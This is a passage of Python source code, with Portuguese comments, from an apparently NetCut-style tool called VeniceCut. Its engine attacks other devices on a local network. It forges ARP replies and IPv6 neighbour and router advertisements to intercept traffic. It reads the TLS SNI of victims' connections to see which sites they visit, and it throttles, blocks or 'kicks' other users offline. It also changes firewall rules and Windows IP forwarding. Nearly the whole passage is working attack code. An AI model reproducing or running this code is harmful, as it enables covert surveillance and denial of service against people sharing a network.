        self.fila = queue.Queue(maxsize=20000)
        self.envio = queue.Queue(maxsize=60000)
        self.sock = None
        self.flows = {}
        self.sni_ok = set()
        self.tv_cache = {}
        self.proxy_proc = None
        self.proxy_active = False
        self.proxy_porta = 8080
        self.diag_on = True
        self.diag_buf = []
        self.diag_lock = threading.Lock()
        self.diag_fh = None
        self.diag_path = None
        self.portal_on = False
        self.portal_url = ""
        self.portal_http = None
        # IPs que o PROPRIO portal colocou em "espiando" sozinho (ninguem
        # clicou Espiar) - serve pra saber quem devolver pra "ok" quando o
        # portal for desligado, sem mexer em quem o usuario espiou por
        # conta propria por outro motivo.
        self._portal_capturados = set()
        # IPs que ja bateram na pagina e foram liberados nesta "rodada" do
        # portal - fica de fora da captura automatica de novo, senao
        # capturar -> visitar a pagina -> liberar -> 8s depois capturado
        # de novo -> preso nos 80/53 de novo vira um looping sem fim.
        self._portal_liberados = set()
        self.portal_th = None
        self.rede_mudou = False

    def add_log(self, msg):
        self.log.append(f"[{time.strftime('%H:%M:%S')}] {msg}")
        del self.log[:-400]
        self.diag(msg, "acao")

    # ---- diagnostico
    def diag(self, msg, nivel="info"):
        if not self.diag_on:
            return
        linha = (f"[{datetime.now().strftime('%H:%M:%S.%f')[:-3]}] "
                 f"[{nivel}] {msg}")
        with self.diag_lock:
            self.diag_buf.append(linha)
            del self.diag_buf[:-4000]
            if self.diag_fh:
                try:
                    self.diag_fh.write(linha + "\n")
                    self.diag_fh.flush()
                except Exception:
                    pass

    def diag_abrir(self):
        if self.diag_fh:
            return
        nome = "diagnostico_" + datetime.now().strftime("%Y%m%d_%H%M%S") + ".log"
        self.diag_path = os.path.join(BASE, nome)
        try:
            self.diag_fh = open(self.diag_path, "w", encoding="utf-8")
        except Exception:
            self.diag_fh = None
        self.diag("=== VeniceCut " + VERSAO + " ===", "inicio")
        self.diag(f"python {sys.version.split()[0]} em {sys.platform}", "inicio")
        self.diag(f"admin={admin_ok()} pasta={BASE}", "inicio")
        self.diag(f"iface={self.iface} ip={self.my_ip} mac={self.my_mac}", "inicio")
        self.diag(f"gateway={self.gw_ip} gw_mac={self.gw_mac} "
                  f"modo_fwd={self.modo_fwd} hotspot={self.hotspot}", "inicio")
        self.diag(f"arquivo de trace: {self.diag_path}", "inicio")
        self._diag_wifi()
        self._diag_arp()
        self._diag_fwd()
        threading.Thread(target=self._diag_loop, daemon=True).start()

    def diag_fechar(self):
        self.diag("=== encerrando ===", "fim")
        with self.diag_lock:
            if self.diag_fh:
                try:
                    self.diag_fh.close()
                except Exception:
                    pass
                self.diag_fh = None

    def _diag_pkt(self, chave, txt):
        agora = time.time()
        if agora - self._diag_cool.get(chave, 0) < 2:
            return
        self._diag_cool[chave] = agora
        self.diag(txt, "pkt")

    def _erro(self, chave, txt):
        agora = time.time()
        if agora - self._erro_cool_map.get(chave, 0) < 1.0:
            return
        self._erro_cool_map[chave] = agora
        self.diag(txt, "erro")

    def _diag_wifi(self):
        try:
            out = subprocess.run(["netsh", "wlan", "show", "interfaces"],
                                 capture_output=True, text=True, errors="replace", timeout=8,
                                 creationflags=CNW).stdout
            limpo = []
            for ln in out.splitlines():
                if any(k in ln for k in ("SSID", "BSSID", "Canal", "Channel",
                                         "Sinal", "Signal", "Receb", "Transm",
                                         "Autentica", "Cifra", "Estado", "State")):
                    limpo.append("    " + ln.strip())
            self.diag("wifi: " + (" | ".join(limpo) if limpo else "(sem dados)"), "wifi")
        except Exception as e:
            self.diag(f"wifi: erro {e}", "wifi")

    def _podar_cool(self):
        # Varios caches so crescem e nunca eram limpos - numa sessao longa
        # (horas/dias, tipico de monitoramento) isso vaza memoria aos
        # poucos. self._cool: janelas de cooldown usadas no codigo sao de
        # 10 a 30s, 10 minutos e bastante folga. sni_ok e um entry por
        # CONEXAO TLS ja vista (nao por aparelho), entao cresce mais rapido
        # que tudo - sem tamanho maximo antes disto.
        agora = time.time()
        corte = agora - 600
        self._cool = {k: v for k, v in self._cool.items() if v > corte}
        with self.lock:
            corte2 = agora - 900
            self.sni_nomes = {k: v for k, v in self.sni_nomes.items() if v[1] > corte2}
        if len(self.sni_ok) > 20000:
            self.sni_ok.clear()

    def _diag_arp(self):
        try:
            out = subprocess.run(["arp", "-a"], capture_output=True, text=True, errors="replace",
                                 timeout=8, creationflags=CNW).stdout
            self.diag("tabela ARP:\n" + out.strip(), "arp")
        except Exception as e:
            self.diag(f"arp: erro {e}", "arp")

    def _diag_fwd(self):
        try:
            reg = run(["reg", "query",
                       r"HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters",
                       "/v", "IPEnableRouter"])
            ipr = (reg.stdout or "").strip().splitlines() if reg else []
            val = [l.strip() for l in ipr if "IPEnableRouter" in l]
            r = run(["sc", "query", "RemoteAccess"])
            st = [l.strip() for l in (r.stdout or "").splitlines() if "STATE" in l.upper()]
            self.diag(f"forwarding: IPEnableRouter={val or '?'} "
                      f"RemoteAccess={st or '?'} fwd_cortado={self._fwd_cortado}", "fwd")
        except Exception as e:
            self.diag(f"fwd: erro {e}", "fwd")

    def _checar_bandas(self):
        # Roda uma vez ao iniciar: identifica se o roteador atual transmite
        # SSIDs separados por banda (ex "Casa" 2.4GHz e "Casa_5G" 5GHz) ou um
        # SSID unico que ja une as duas bandas (band-steering). So avisa:
        # nao muda o comportamento sozinho, porque quando as bandas sao
        # bridged pelo roteador (o caso comum) o ARP/relay continuam
        # funcionando normalmente, pois atuam na LAN/gateway, nao na banda.
        try:
            out = subprocess.run(["netsh", "wlan", "show", "interfaces"],
                                 capture_output=True, text=True, errors="replace", timeout=8,
                                 creationflags=CNW).stdout
            m = re.search(r"^\s*SSID\s*:\s*(.+)$", out, re.M)
            atual = m.group(1).strip() if m else ""
            if not atual:
                return
            out2 = subprocess.run(["netsh", "wlan", "show", "networks"],
                                  capture_output=True, text=True, errors="replace", timeout=8,
                                  creationflags=CNW).stdout
            ssids = [s.strip() for s in
                     re.findall(r"^\s*SSID\s+\d+\s*:\s*(.+)$", out2, re.M) if s.strip()]
            sufixo = re.compile(r"[-_ ]?(5g|5ghz|2\.4g|2g|24g)$", re.I)
            base = sufixo.sub("", atual).strip()
            irmas = [s for s in ssids
                     if s != atual and base and sufixo.sub("", s).strip() == base]
            if irmas:
                self.add_log(f"rede com bandas separadas: conectado em '{atual}', "
                             f"banda irma visivel: {', '.join(irmas)}. Normalmente "
                             f"e a mesma LAN/gateway, mas se um aparelho sumir do "
                             f"scan, confira se ele esta na outra banda.")
                self.diag(f"bandas: ssid_atual={atual} irmas={irmas}", "wifi")
            else:
                self.diag(f"bandas: ssid_atual={atual} sem banda irma visivel "
                          f"(banda unica ou band-steering)", "wifi")
        except Exception as e:
            self.diag(f"bandas: erro {e}", "wifi")

    def _checar_rede_mudou(self):
        # Ate aqui, iface/ip/gateway sao resolvidos 1x no main() e nunca
        # revistos: se o Wi-Fi mudar de rede (outra SSID, outro roteador,
        # ou o mesmo roteador trocando de MAC), o engine continua envenenando
        # ARP e relayando pacotes para um gateway que nao existe mais naquela
        # rede, quebrando tudo ate reiniciar o VeniceCut. Aqui so detectamos
        # e paramos com seguranca (restaura ARP, avisa); refazer toda a
        # deteccao/relay ao vivo exigiria reconstruir o Engine inteiro.
        if self.rede_mudou:
            return
        try:
            gw_atual = _gateway_ip()
            ip_atual = _local_ip_for(gw_atual) if gw_atual else None
        except Exception:
            return
        if not gw_atual or not ip_atual:
            return
        if gw_atual == self.gw_ip and ip_atual == self.my_ip:
            return
        self.rede_mudou = True
        self.add_log(f"REDE MUDOU: antes {self.my_ip} via gateway {self.gw_ip}, agora "
                     f"{ip_atual} via {gw_atual}. Fechando a vigilancia desta rede "
                     f"antiga; feche e abra o VeniceCut de novo para o ARP/relay "
                     f"funcionarem direito na rede nova.")
        self.diag(f"rede mudou: gw {self.gw_ip}->{gw_atual} ip {self.my_ip}->{ip_atual}",
                  "wifi")
        try:
            self.restore_all()
        except Exception as e:
            self._erro("rede_mudou", f"erro ao restaurar apos troca de rede: {e}")

    def _diag_loop(self):
        n = 0
        while not self.stop:
            time.sleep(5)
            n += 1
            self._diag_wifi()
            if n % 3 == 0:
                self._diag_arp()
                self._diag_fwd()
                self._checar_rede_mudou()
                self._podar_cool()
            self.diag(f"contadores: pkts={self.pkts} relay={self.fwd_pkts} "
                      f"veneno_ok={self.arp_ok} sinkhole={self.sinkhole} "
                      f"direto={self.arp_falhou} perdidos={self.perdidos} "
                      f"fila={self.envio.qsize()} "
                      f"devices={len(self.devices)} "
                      f"estados={{{', '.join(d.ip + ':' + d.state for d in self.devices.values())}}}",
                      "contador")

    # ---- MAC real
    def _mac_alvo(self, d):
        if not d:
            return ""
        m = norm(d.mac)
        if m and m not in (self.my_mac, FAKE_MAC):
            return m
        return ""

    # ---- nomes de destino
    def _bloco_nome(self, ip):
        try:
            a = ipaddress.ip_address(ip)
        except Exception:
            return ""
        for rede, nome in _REDES_NOME:
            try:
                if a in rede:
                    return nome
            except Exception:
                continue
        return ""

    def _ptr(self, ip):
        agora = time.time()
        dado = self.ptr_nomes.get(ip)
        if dado:
            if agora - dado[1] < TTL_PTR:
                return dado[0] or ""
            self.ptr_nomes.pop(ip, None)
        if ip in self.ptr_curso:
            return ""
        self.ptr_curso.add(ip)

        def _t():
            nome = ""
            try:
                nome = socket.gethostbyaddr(ip)[0]
            except Exception:
                nome = ""
            with self.lock:
                self.ptr_nomes[ip] = (nome, time.time())
                self.ptr_curso.discard(ip)
        threading.Thread(target=_t, daemon=True).start()
        return ""

    def _nome_de(self, ip):
        agora = time.time()
        dado = self.sni_nomes.get(ip)
        if dado:
            if agora - dado[1] < TTL_SNI:
                return dado[0]
            self.sni_nomes.pop(ip, None)
        dado = self.nomes_ip.get(ip)
        if dado:
            if agora - dado[1] < 900:
                return dado[0]
            self.nomes_ip.pop(ip, None)
        nome = self._bloco_nome(ip)
        if nome:
            return nome
        return self._ptr(ip)

    def _nome_do_pacote(self, p, dst):
        host = None
        if TCP in p and Raw in p and p[TCP].dport == 443:
            chave = (p[IP].src, p[TCP].sport)
            self.flows[chave] = (self.flows.get(chave, b"") + bytes(p[Raw].load))[-6144:]
            if chave not in self.sni_ok:
                host = self._sni(self.flows[chave])
                if host:
                    self.sni_ok.add(chave)
                    with self.lock:
                        self.sni_nomes[dst] = (host, time.time())
                    self.diag(f"SNI {p[IP].src} => {host}", "tls")
        if not host:
            host = self._nome_de(dst)
        return host

    # ---- forwarding
    def preparar_forwarding(self):
        if self.modo_fwd == "python":
            self._desliga_sistema()
            self.add_log("Relay proprio ativo.")
            return
        # "auto" so pode decidir DEPOIS de tentar ligar o roteamento nativo:
        # IPEnableRouter=0 e o padrao de fabrica do Windows (nunca foi
        # ligado ainda), entao checar o valor ANTES de chamar
        # _liga_sistema() sempre lia 0 e desistia na hora, sem nunca
        # tentar o modo nativo - por isso o app rodava 100% das vezes no
        # relay python (mais fragil: depende do filtro do sniffer e de
        # processar cada pacote em Python) mesmo quando o Windows
        # conseguiria rotear nativamente. _liga_sistema() ja confirma
        # sozinho se o servico realmente subiu antes de dizer que deu
        # certo, entao o fallback abaixo continua seguro.
        if self._liga_sistema():
            self.modo_fwd = "sistema"
            self.add_log("Roteamento do Windows ativo.")
        else:
            self.modo_fwd = "python"
            self._desliga_sistema()
            self.add_log("Roteamento do sistema falhou. Usando relay proprio.")

    def _liga_sistema(self):
        if IS_LINUX:
            run(["sysctl", "-w", "net.ipv4.ip_forward=1"])
            return True
        if not IS_WIN:
            return False
        run(["sc", "start", "RemoteAccess"])
        time.sleep(1.2)
        r = run(["sc", "query", "RemoteAccess"])
        if not (r and "RUNNING" in (r.stdout or "").upper()):
            self.diag("liga-sistema: RemoteAccess nao subiu", "fwd")
            return False
        run(["reg", "add", r"HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters",
             "/v", "IPEnableRouter", "/t", "REG_DWORD", "/d", "1", "/f"])
        run(["netsh", "interface", "ipv4", "set", "global", "forwarding=enabled"])
        self.diag("liga-sistema: forwarding habilitado no kernel", "fwd")
        return True

    def _desliga_sistema(self):
        if IS_LINUX:
            run(["sysctl", "-w", "net.ipv4.ip_forward=0"])
        elif IS_WIN:
            run(["reg", "add", r"HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters",
                 "/v", "IPEnableRouter", "/t", "REG_DWORD", "/d", "0", "/f"])
            run(["netsh", "interface", "ipv4", "set", "global", "forwarding=disabled"])
            try:
                run(["netsh", "interface", "ipv4", "set", "interface", self.iface,
                     "forwarding=disabled"])
            except Exception:
                pass
            run(["sc", "stop", "RemoteAccess"])
            self.diag("desliga-sistema: forwarding desabilitado e servico parado", "fwd")

    def _ajustar_forwarding(self):
        cortados = any(d.state in ("blocked", "cut", "kicked")
                       for d in self.devices.values())
        if cortados == self._fwd_cortado:
            return
        self._fwd_cortado = cortados
        if cortados:
            self._desliga_sistema()
            self.add_log("repasse desligado (corte real)")
        elif self.modo_fwd == "sistema":
            self._liga_sistema()
            self.add_log("repasse religado")

    # ---- firewall
    def _v6_do(self, ip):
        with self.lock:
            d = self.devices.get(ip)
        if not d:
            return []
        alvo = self._mac_alvo(d)
        if not alvo:
            return []
        try:
            r = run(["netsh", "interface", "ipv6", "show", "neighbors"], 8)
            alvos = []
            for ln in (r.stdout or "").splitlines():
                p = ln.split()
                if len(p) >= 2 and norm(p[1]) == alvo and ":" in p[0]:
                    alvos.append(p[0])
            return alvos
        except Exception:
            return []

    def fw_block(self, ip):
        if IS_LINUX:
            for d in ("INPUT", "OUTPUT"):
                run(["iptables", "-I", d, "-s", ip, "-j", "DROP"])
                run(["iptables", "-I", d, "-d", ip, "-j", "DROP"])
            return True
        if not IS_WIN:
            return False
        marca = ip.replace(".", "_")
        ok = True
        for d in ("in", "out"):
            r = run(["netsh", "advfirewall", "firewall", "add", "rule",
                     f"name=VC_{marca}_{d}", f"dir={d}", "action=block",
                     f"remoteip={ip}"])
            self.diag(f"fw_block {ip} dir={d} rc={r.returncode if r else 'None'}", "fw")
            ok = ok and bool(r and r.returncode == 0)

        v6 = self._v6_do(ip)
        with self.lock:
            self.v6_bloqueados[ip] = v6
        self.diag(f"fw_block {ip} vizinhos ipv6={v6}", "fw")
        for i, addr in enumerate(v6):
            for d in ("in", "out"):
                run(["netsh", "advfirewall", "firewall", "add", "rule",
                     f"name=VC_{marca}_v6_{i}_{d}", f"dir={d}", "action=block",
                     f"remoteip={addr}"])
        return ok

    def fw_unblock(self, ip):
        marca = ip.replace(".", "_")
        if IS_WIN:
            for d in ("in", "out"):
                run(["netsh", "advfirewall", "firewall", "delete", "rule",
                     f"name=VC_{marca}_{d}"])
            for p in (443, 853, 784):
                run(["netsh", "advfirewall", "firewall", "delete", "rule",
                     f"name=VC_{marca}_p{p}"])
            with self.lock:
                v6 = self.v6_bloqueados.pop(ip, [])
            for i in range(len(v6) + 2):
                for d in ("in", "out"):
                    run(["netsh", "advfirewall", "firewall", "delete", "rule",
                         f"name=VC_{marca}_v6_{i}_{d}"])
            self.diag(f"fw_unblock {ip} regras removidas", "fw")
        elif IS_LINUX:
            for d in ("INPUT", "OUTPUT"):
                run(["iptables", "-D", d, "-s", ip, "-j", "DROP"])
                run(["iptables", "-D", d, "-d", ip, "-j", "DROP"])

    def fw_forte(self, ip, ligar):
        if not IS_WIN:
            return
        marca = ip.replace(".", "_")
        for p in (443, 853, 784):
            if ligar:
                run(["netsh", "advfirewall", "firewall", "add", "rule",
                     f"name=VC_{marca}_p{p}", "dir=out", "action=block",
                     f"remoteip={ip}", f"remoteport={p}", "protocol=UDP"])
            else:
                run(["netsh", "advfirewall", "firewall", "delete", "rule",
                     f"name=VC_{marca}_p{p}"])
        self.diag(f"fw_forte {ip} ligar={ligar}", "fw")

    def fw_app(self, ip, ligar):
        if not IS_WIN:
            return
        marca = ip.replace(".", "_")
        for p in self.portas_app:
            for proto in ("TCP", "UDP"):
                nome = f"VC_{marca}_app_{proto}_{p}"
                if ligar:
                    run(["netsh", "advfirewall", "firewall", "add", "rule",
                         f"name={nome}", "dir=out", "action=block",
                         f"remoteip={ip}", f"remoteport={p}", f"protocol={proto}"])
                else:
                    run(["netsh", "advfirewall", "firewall", "delete", "rule",
                         f"name={nome}"])
        self.diag(f"fw_app {ip} ligar={ligar} portas={sorted(self.portas_app)}", "fw")

    # ---- envio
    def _sendp(self, pkt):
        if self.stop:
            try:
                sendp(pkt, iface=self.iface, verbose=0)
            except Exception:
                pass
            return
        try:
            self.envio.put_nowait(pkt)
        except queue.Full:
            self.perdidos += 1
            self._erro("envio_cheio", "fila de envio cheia")

    # ---- veneno
    def _poison(self, ip, mac, hw):
        dst = mac or BRD
        hwd = mac or BRD
        pacotes = (
            Ether(dst=dst, src=self.my_mac) / ARP(op=2, psrc=self.gw_ip, hwsrc=hw, pdst=ip, hwdst=hwd),
            Ether(dst=BRD, src=self.my_mac) / ARP(op=2, psrc=self.gw_ip, hwsrc=hw, pdst=ip, hwdst=BRD),
            Ether(dst=self.gw_mac, src=self.my_mac) / ARP(op=2, psrc=ip, hwsrc=hw, pdst=self.gw_ip, hwdst=self.gw_mac),
            Ether(dst=BRD, src=self.my_mac) / ARP(op=2, psrc=ip, hwsrc=hw, pdst=self.gw_ip, hwdst=BRD),
        )
        for p in pacotes:
            self._sendp(p)
        self.diag(f"veneno -> {ip} mac={mac or 'BRD'} anunciando={hw}", "veneno")

    def _hw_do_estado(self, st):
        # SEMPRE usar o MAC real do adaptador para evitar corte de internet
        # FAKE_MAC causava perda de conectividade pois o trafego ia para MAC inexistente
        return self.my_mac

    def _reforcar(self, ip, mac):
        agora = time.time()
        if agora - self._reforco.get(ip, 0) < 1.0:
            return
        self._reforco[ip] = agora
        with self.lock:
            d = self.devices.get(ip)
            st = d.state if d else "blocked"
        hw = self._hw_do_estado(st)
        self.diag(f"REFORCO reativo para {ip} hw={hw} estado={st}", "veneno")
        for _ in range(2):
            self._poison(ip, mac, hw)
        self._poison6(mac, hw)

    def _ll_gateway(self):
        if self._gw_ll:
            return self._gw_ll
        ll = link_local(self.gw_mac)
        try:
            r = run(["netsh", "interface", "ipv6", "show", "neighbors"], 8)
            for ln in (r.stdout or "").splitlines():
                p = ln.split()
                if len(p) >= 2 and norm(p[1]) == self.gw_mac and ":" in p[0]:
                    ll = p[0]
                    break
        except Exception:
            pass
        self._gw_ll = ll
        self.diag(f"link-local do gateway: {ll}", "ipv6")
        return ll

    def _poison6(self, mac, hw):
        if not mac:
            return
        try:
            ll_gw = self._ll_gateway()
            ll_dev = link_local(mac)
            for alvo in (ll_dev, "ff02::1"):
                pkt = (Ether(dst=mac if alvo == ll_dev else MC6, src=self.my_mac) /
                       IPv6(src=ll_gw, dst=alvo, hlim=255) /
                       ICMPv6ND_NA(tgt=ll_gw, R=1, S=1, O=1) /
                       ICMPv6NDOptDstLLAddr(lladdr=hw))
                self._sendp(pkt)
        except Exception as e:
            self._erro("veneno6", f"erro veneno ipv6: {e}")

    def _ra_mata(self):
        try:
            ll = link_local(self.my_mac)
            pkt = (Ether(dst=MC6, src=self.my_mac) /
                   IPv6(src=ll, dst="ff02::1", hlim=255) /
                   ICMPv6ND_RA(chlim=64, routerlifetime=0) /
                   ICMPv6NDOptSrcLLAddr(lladdr=self.my_mac))
            self._sendp(pkt)
            self.diag("RA com routerlifetime=0 enviado", "ipv6")
        except Exception:
            pass

    def _restore(self, ip, mac, vezes=6):
        dst = mac or BRD
        self.diag(f"restaurando {ip} mac={mac or 'BRD'} ({vezes}x)", "veneno")
        for _ in range(vezes):
            self._sendp(Ether(dst=dst, src=self.gw_mac) / ARP(op=2, psrc=self.gw_ip,
                                                              hwsrc=self.gw_mac,
                                                              pdst=ip, hwdst=dst))
            self._sendp(Ether(dst=self.gw_mac, src=mac or self.my_mac) /
                        ARP(op=2, psrc=ip, hwsrc=mac or self.my_mac,
                            pdst=self.gw_ip, hwdst=self.gw_mac))
            self._sendp(Ether(dst=BRD, src=self.gw_mac) / ARP(op=2, psrc=self.gw_ip,
                                                              hwsrc=self.gw_mac,
                                                              pdst=ip, hwdst=BRD))
            time.sleep(0.04)

    def _poison_loop(self):
        while not self.stop:
            with self.lock:
                itens = [(d.ip, self._mac_alvo(d), d.state)
                         for d in self.devices.values() if d.state != "ok"]
            cortado = False
            for ip, mac, st in itens:
                hw = self._hw_do_estado(st)
                if hw == FAKE_MAC:
                    cortado = True
                try:
                    for _ in range(3 if hw == FAKE_MAC else 1):
                        self._poison(ip, mac, hw)
                    # So "blocked"/"kicked" devem perder o IPv6: nao existe
                    # relay de IPv6 real (so forjamos NA/RA nossos), entao
                    # redirecionar o gateway v6 de um aparelho "limited" ou
                    # "spy" para nos mesmos derrubaria a internet dele sem
                    # motivo (era outro jeito do Android "travar a internet
                    # toda": "limited" caia nesse "!= spy" e perdia o IPv6).
                    if st in ("blocked", "cut", "kicked"):
                        self._poison6(mac, hw)
                    if hw == FAKE_MAC and mac:
                        self._sendp(Ether(dst=mac, src=self.my_mac) / IP(dst=ip) / ICMP())
                except Exception:
                    pass
            if cortado:
                self._ra_mata()
            time.sleep(0.7)

    def _sender(self):
        lote = []
        while not self.stop:
            if not lote:
                try:
                    lote.append(self.envio.get(timeout=0.2))
                except queue.Empty:
                    continue
            while len(lote) < LOTE_ENVIO:
                try:
                    lote.append(self.envio.get_nowait())
                except queue.Empty:
                    break
            if self.sock is None:
                try:
                    self.sock = conf.L2socket(iface=self.iface)
                    self.diag("envio: socket L2 aberto", "envio")
                except Exception as e:
                    self._erro("sock", f"envio: falha ao abrir socket: {e}")
                    time.sleep(0.5)
                    continue
            enviados = 0
            falhou = False
            for p in lote:
                try:
                    self.sock.send(p)
                    enviados += 1
                except Exception as e:
                    self._erro("sock_send", f"envio: erro no socket: {e}")
                    falhou = True
                    break
            if falhou:
                lote = lote[enviados:]
                try:
                    self.sock.close()
                except Exception:
                    pass
                self.sock = None
            else:
                lote = []
        try:
            if self.sock:
                self.sock.close()
        except Exception:
            pass

    # ---- sniffer sob demanda
    def _garantir_sniffer(self):
        if self.sniff_th and self.sniff_th.is_alive():
            return
        self.sniff_on = True
        self.sniff_th = threading.Thread(target=self._sniff_loop, daemon=True)
        self.sniff_th.start()
        self.add_log("captura ligada.")

    def _parar_sniffer(self):
        if self.sniff_on:
            self.sniff_on = False
            self.sniff_ok = False
            self.add_log("captura desligada.")

    def _tem_ativo(self):
        return bool(self.bloqueados_fw) or any(
            d.state != "ok" for d in self.devices.values())

    # ---- acoes
    def spy(self, ip):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.state = "spy"
            mac = self._mac_alvo(d)
        self.diag(f"ESPiar {ip} mac={mac or '(desconhecido)'}", "acao")
        self._poison(ip, mac, self.my_mac)
        self._garantir_sniffer()
        if self.portas_app:
            self.fw_app(ip, True)
        db_add("espiar", ip, mac)
        self.add_log(f"espiando {ip}")

    def despioar(self, ip):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.state = "ok"
            d.limit_kbps = 0
            mac = self._mac_alvo(d)
        self.shaper.limpar(ip)
        self.fw_forte(ip, False)
        if self.portas_app:
            self.fw_app(ip, False)
        if ip in self.bloqueados_fw:
            self.fw_unblock(ip)
            with self.lock:
                self.bloqueados_fw.discard(ip)
        self._restore(ip, mac, 6)
        self._ajustar_forwarding()
        db_add("despioar", ip, mac)
        self.add_log(f"{ip} liberado")
        if not self._tem_ativo():
            self._parar_sniffer()

    def limit(self, ip, kbit):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.state = "limited"
            d.limit_kbps = kbit
            mac = self._mac_alvo(d)
        self.shaper.limitar(ip, kbit)
        self._poison(ip, mac, self.my_mac)
        self._garantir_sniffer()
        self.add_log(f"{ip} limitado a {kbit} kbit/s")

    def unlimit(self, ip):
        # Antes isto forcava o estado pra "spy" (ficava marcado "espiando" e
        # continuava envenenado mesmo sem nenhum limite), entao quem so
        # queria tirar o limite de velocidade acabava, sem querer, deixando
        # o aparelho sob vigilancia pra sempre. Agora volta pro normal de
        # verdade, igual o despioar() faz.
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.limit_kbps = 0
            d.state = "ok"
            mac = self._mac_alvo(d)
        self.shaper.limpar(ip)
        self._restore(ip, mac, 6)
        self._ajustar_forwarding()
        db_add("liberar_limite", ip, mac)
        self.add_log(f"{ip} sem limite de velocidade (voltou ao normal)")
        if not self._tem_ativo():
            self._parar_sniffer()

    def _checar_veneno(self, ip):
        # arp_ok/arp_falhou sao contadores GLOBAIS (pra barra de status
        # mostrar o total da sessao) - usa-los aqui pra julgar UM aparelho
        # especifico dava veredito errado sempre que outro aparelho
        # qualquer (outro em "spy", por exemplo) estivesse gerando trafego
        # ao mesmo tempo. _arp_ok_ip/_arp_falhou_ip sao por IP, contados
        # junto dos globais em _relay(), sem esse problema.
        base = self._arp_falhou_ip.get(ip, 0)
        okbase = self._arp_ok_ip.get(ip, 0)
        time.sleep(10)
        with self.lock:
            d = self.devices.get(ip)
        if not d or d.state not in ("blocked", "cut", "kicked"):
            return
        falhou = self._arp_falhou_ip.get(ip, 0) - base
        ok = self._arp_ok_ip.get(ip, 0) - okbase
        if falhou > 3 and ok < 2:
            self.add_log(f"ATENCAO: {ip} ignora o veneno e responde direto ao "
                         f"roteador. Roteador com protecao ARP.")
        elif ok > 3:
            # _hw_do_estado() sempre devolve o MAC real do adaptador (nunca
            # FAKE_MAC, de proposito - ver o comentario la), entao quem
            # aceita o veneno responde pro MAC real, nao pro falso; o corte
            # de internet continua garantido pelo DROP de _relay() pra
            # quem esta "blocked"/"kicked". So corrigindo a mensagem pra
            # nao afirmar algo que nao e mais verdade.
            self.add_log(f"{ip} aceitou o veneno (trafego sendo roteado por voce).")

    def block(self, ip):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.state = "blocked"
            mac = self._mac_alvo(d)
        self.diag(f"BLOQUEAR {ip} mac={mac or '(desconhecido)'}", "acao")
        ok = self.fw_block(ip)
        if ok:
            with self.lock:
                self.bloqueados_fw.add(ip)
            if self.modo_forte:
                self.fw_forte(ip, True)
        self._poison(ip, mac, FAKE_MAC)
        self._poison6(mac, FAKE_MAC)
        self._garantir_sniffer()
        self._ajustar_forwarding()
        threading.Thread(target=self._checar_veneno, args=(ip,), daemon=True).start()
        db_add("bloquear", ip, mac)
        self.add_log(f"BLOQUEADO {ip}" +
                     ("" if ok else " (firewall falhou, corte por ARP)"))

    def unblock(self, ip):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return
            d.state = "spy"
            mac = self._mac_alvo(d)
        self.diag(f"DESBLOQUEAR {ip}", "acao")
        if ip in self.bloqueados_fw:
            self.fw_unblock(ip)
            with self.lock:
                self.bloqueados_fw.discard(ip)
        self._poison(ip, mac, self.my_mac)
        self._garantir_sniffer()
        self._ajustar_forwarding()
        if self.portas_app:
            self.fw_app(ip, True)
        db_add("desbloquear", ip, mac)
        self.add_log(f"{ip} desbloqueado")

    def kick(self, ip, segundos=20, ciclos=4):
        with self.lock:
            d = self.devices.get(ip)
            if not d:
                return False
            d.state = "kicked"
            mac = self._mac_alvo(d)
        # Expulsar so confiava em veneno ARP/NDP - sem a regra de firewall
        # que o Bloquear ja usa, era a UNICA camada de defesa: se o ARP
        # falhar por qualquer motivo (roteador com protecao anti-spoof,
        # ARP estatico no aparelho, uma corrida de tempo), nada mais
        # impedia o aparelho de voltar a navegar durante a expulsao.
        # Com a regra de firewall, mesmo que o veneno falhe o trafego
        # ainda e barrado se passar pelo roteamento nativo do Windows.
        ok_fw = self.fw_block(ip)
        if ok_fw:
            with self.lock:
                self.bloqueados_fw.add(ip)
            if self.modo_forte:
                self.fw_forte(ip, True)
        self._garantir_sniffer()
        self._ajustar_forwarding()
        threading.Thread(target=self._checar_veneno, args=(ip,), daemon=True).start()
        db_add("expulsar", ip, mac)
        self.add_log(f"EXPULSO {ip} por {segundos}s" +
                     ("" if ok_fw else " (firewall falhou, so por ARP)"))
        self.diag(f"EXPULSAR {ip} mac={mac or '(desconhecido)'} {segundos}s", "acao")
        threading.Thread(target=self._kick_loop,
                         args=(ip, mac, segundos, ciclos), daemon=True).start()
        return True

    def _kick_loop(self, ip, mac, segundos, ciclos):
        espera = max(2, segundos // max(1, ciclos))
        for i in range(ciclos):
            with self.lock:
                d = self.devices.get(ip)
                if not d or d.state != "kicked":
                    return
            self._poison(ip, mac, FAKE_MAC)
            self._poison6(mac, FAKE_MAC)
            if mac:
                self._sendp(Ether(dst=mac, src=self.my_mac) / IP(dst=ip) / ICMP())
            self.add_log(f"expulsando {ip} ({i + 1}/{ciclos})")
            time.sleep(espera)
        with self.lock:
            d = self.devices.get(ip)
            if d and d.state == "kicked":
                d.state = "ok"
                mac = self._mac_alvo(d)
        if ip in self.bloqueados_fw:
            self.fw_unblock(ip)
            self.fw_forte(ip, False)
            with self.lock:
                self.bloqueados_fw.discard(ip)
        self._restore(ip, mac, 8)
        self._ajustar_forwarding()
        self.add_log(f"{ip} voltou apos expulsao")

    def spy_all(self):
        for ip in list(self.devices):
            self.spy(ip)

    def block_all(self):
        for ip in list(self.devices):
            self.block(ip)

    def restore_all(self):
        self.diag("RESTAURAR TUDO", "acao")
        self.modo_forte = False
        with self.lock:
            itens = list(self.devices.items())
            pend = list(self.bloqueados_fw)
            self.bloqueados_fw.clear()
            apps = list(self.apps_ativos)
            for d in self.devices.values():
                d.state = "ok"
                d.limit_kbps = 0
        for ip in pend:
            self.fw_unblock(ip)
            self.fw_forte(ip, False)
        for nome in apps:
            self.liberar_app(nome)
        for ip, d in itens:
            self.shaper.limpar(ip)
            self.fw_forte(ip, False)
            self._restore(ip, self._mac_alvo(d), 6)
        self._fwd_cortado = False
